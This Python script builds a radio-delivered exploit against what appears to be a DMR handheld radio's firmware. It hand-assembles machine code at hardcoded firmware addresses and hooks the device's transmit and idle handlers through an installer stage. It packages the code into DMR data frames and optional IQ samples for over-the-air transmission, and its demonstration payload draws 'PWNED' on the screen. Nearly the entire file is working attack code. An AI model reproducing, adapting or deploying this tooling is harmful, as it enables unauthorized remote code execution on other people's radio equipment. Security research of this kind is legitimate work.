#!/usr/bin/env python3
""".032 RF-delivered CPS/LED payload plus a returning deferred-UI PWNED draw."""
import argparse,json,struct
from pathlib import Path
import build_led_cps as P
from compile_dmr_packet import make_plan,encode_iq,sha
QUEUE=0x43110
DRAW=0x43160
TEXT=0x431f0
PHASE=0x4320c
DRAWS=0x43210
DRAW_TCB=0x43214
DEFCB=0x3e16c
DRAW_STRING=0x03018578
POST_UI=0x03054c4c

def call12(addr):return P.imm(12,addr)+P.h(0x7bf1)
def build(text="PWNED",row=290,column=6,foreground=0xffff,background=0):
 rawtext=text.encode("ascii")
 if not 1<=len(rawtext)<=15 or any(x<32 or x>126 for x in rawtext):raise ValueError("text must be 1..15 printable ASCII bytes")
 if not(0<=row<320 and 0<=column<240 and 0<=foreground<=65535 and 0<=background<=65535):raise ValueError("invalid screen coordinates or RGB565 color")
 body,ledlen,wraplen=P.resident(required_counter=DRAWS);body=bytearray(body)+bytearray(0x200-len(body))
 assert body[ledlen-2:ledlen]==bytes.fromhex('3c78')
 body[ledlen-2:ledlen+8]=P.imm(3,QUEUE)+P.h(0x780c)
 q=bytearray(bytes.fromhex('d014'))
 q+=P.imm(2,0x42408)+P.ld(3,2)+P.h(0x4b67) # r3 = tick >> 7
 q+=P.imm(2,PHASE)+P.ld(0,2)+P.h(0x64c2) # cmpne r0,r3
 equal=len(q);q+=b'\0\0'
 q+=P.st(3,2)+P.imm(2,DEFCB)+P.ld(0,2)+P.h(0x3840)
 busy=len(q);q+=b'\0\0'
 q+=P.imm(3,DRAW)+P.st(3,2)+P.imm(0,4)+P.call(POST_UI)
 end=len(q);q+=bytes.fromhex('9014')
 q[equal:equal+2]=P.h(0x0c00|((end-equal)//2))
 q[busy:busy+2]=P.h(0x0800|((end-busy)//2))
 assert len(q)<=DRAW-QUEUE
 body[QUEUE-P.RESIDENT:QUEUE-P.RESIDENT+len(q)]=q
 d=bytearray(bytes.fromhex('d0142114')) # save lr; fifth argument
 d+=P.imm(2,0x42238)+P.ld(3,2)+P.imm(2,DRAW_TCB)+P.st(3,2)
 d+=P.imm(0,background)+P.h(0xb800) # fifth argument at sp+0
 d+=P.imm(0,row)+P.imm(1,column)+P.imm(2,TEXT)+P.imm(3,foreground)+call12(DRAW_STRING)
 d+=P.imm(2,DRAWS)+P.ld(3,2)+P.h(0x2300)+P.st(3,2)
 d+=bytes.fromhex('01149014')
 assert len(d)<=TEXT-DRAW
 body[DRAW-P.RESIDENT:DRAW-P.RESIDENT+len(d)]=d
 body[TEXT-P.RESIDENT:TEXT-P.RESIDENT+len(rawtext)+1]=rawtext+b'\0'
 def installer(source):
  return (bytes.fromhex('d014')+P.store_const(P.IDLE,0)+P.imm(0,P.RESIDENT)+P.imm(1,source)+P.imm(2,len(body))+P.call(0x2b338)+P.store_const(P.ORIGINAL_TX,0x0302b2e8)+b''.join(P.store_const(a,0) for a in (P.COUNT,P.REPLIES,PHASE,DRAWS,DRAW_TCB))+P.store_const(P.CPS_TX,P.CPS_WRAPPER)+P.store_const(P.IDLE,P.RESIDENT)+bytes.fromhex('9014'))
 ins=installer(0);ins=installer(P.STAGE+len(ins));code=ins+body
 assert len(code)<=742
 return bytes(code),bytes(body),dict(stage=P.STAGE,installer_length=len(ins),resident=P.RESIDENT,resident_length=len(body),stage_sha256=sha(code),resident_sha256=sha(body),queue=QUEUE,queue_length=len(q),draw=DRAW,draw_length=len(d),text=TEXT,draw_count=DRAWS,draw_tcb=DRAW_TCB,phase=PHASE,defcb=DEFCB,draw_string=DRAW_STRING,post_ui=POST_UI)

def main():
 ap=argparse.ArgumentParser(description=__doc__);ap.add_argument('--dst',type=int,default=123);ap.add_argument('--iq',choices=['cs8','sc16q11']);ap.add_argument('--out',type=Path,required=True);ap.add_argument('--text',default='PWNED');ap.add_argument('--row',type=int,default=290);ap.add_argument('--column',type=int,default=6);ap.add_argument('--foreground',type=lambda s:int(s,0),default=0xffff);ap.add_argument('--background',type=lambda s:int(s,0),default=0);ap.add_argument('--src',type=int,default=1234567);ap.add_argument('--seq',type=int,default=0);ap.add_argument('--amp',type=float,default=.9);a=ap.parse_args();a.out.mkdir(parents=True,exist_ok=False)
 code,body,layout=build(a.text,a.row,a.column,a.foreground,a.background);plan,content,frames=make_plan(P.IDLE,struct.pack('<I',P.STAGE),mode='complete_exact',tail=bytes(6),stage=code,dst=a.dst,src=a.src,cc=1,seq=a.seq)
 frames=[frames[1]]*64+frames;plan['warmup_blocks']=64;plan['frame_kinds']=['1/2_DATA']*64+['DATA_HEAD']+['1/2_DATA']*83;plan['frame_bytes_sha256']=sha(b''.join(frames));plan['screen_payload']=layout
 for n,b in [('rx-installer.bin',code),('resident-code.bin',body),('dmr-message.bin',content),('dmr-records.bin',b''.join(frames))]:(a.out/n).write_bytes(b)
 if a.iq:
  plan['iq']=encode_iq(plan,frames,a.out/('transmit.'+a.iq),a.iq,a.amp);plan['iq']['path']='transmit.'+a.iq
 (a.out/'plan.json').write_text(json.dumps(plan,indent=2)+'\n');print(json.dumps(layout,indent=2))
if __name__=='__main__':main()
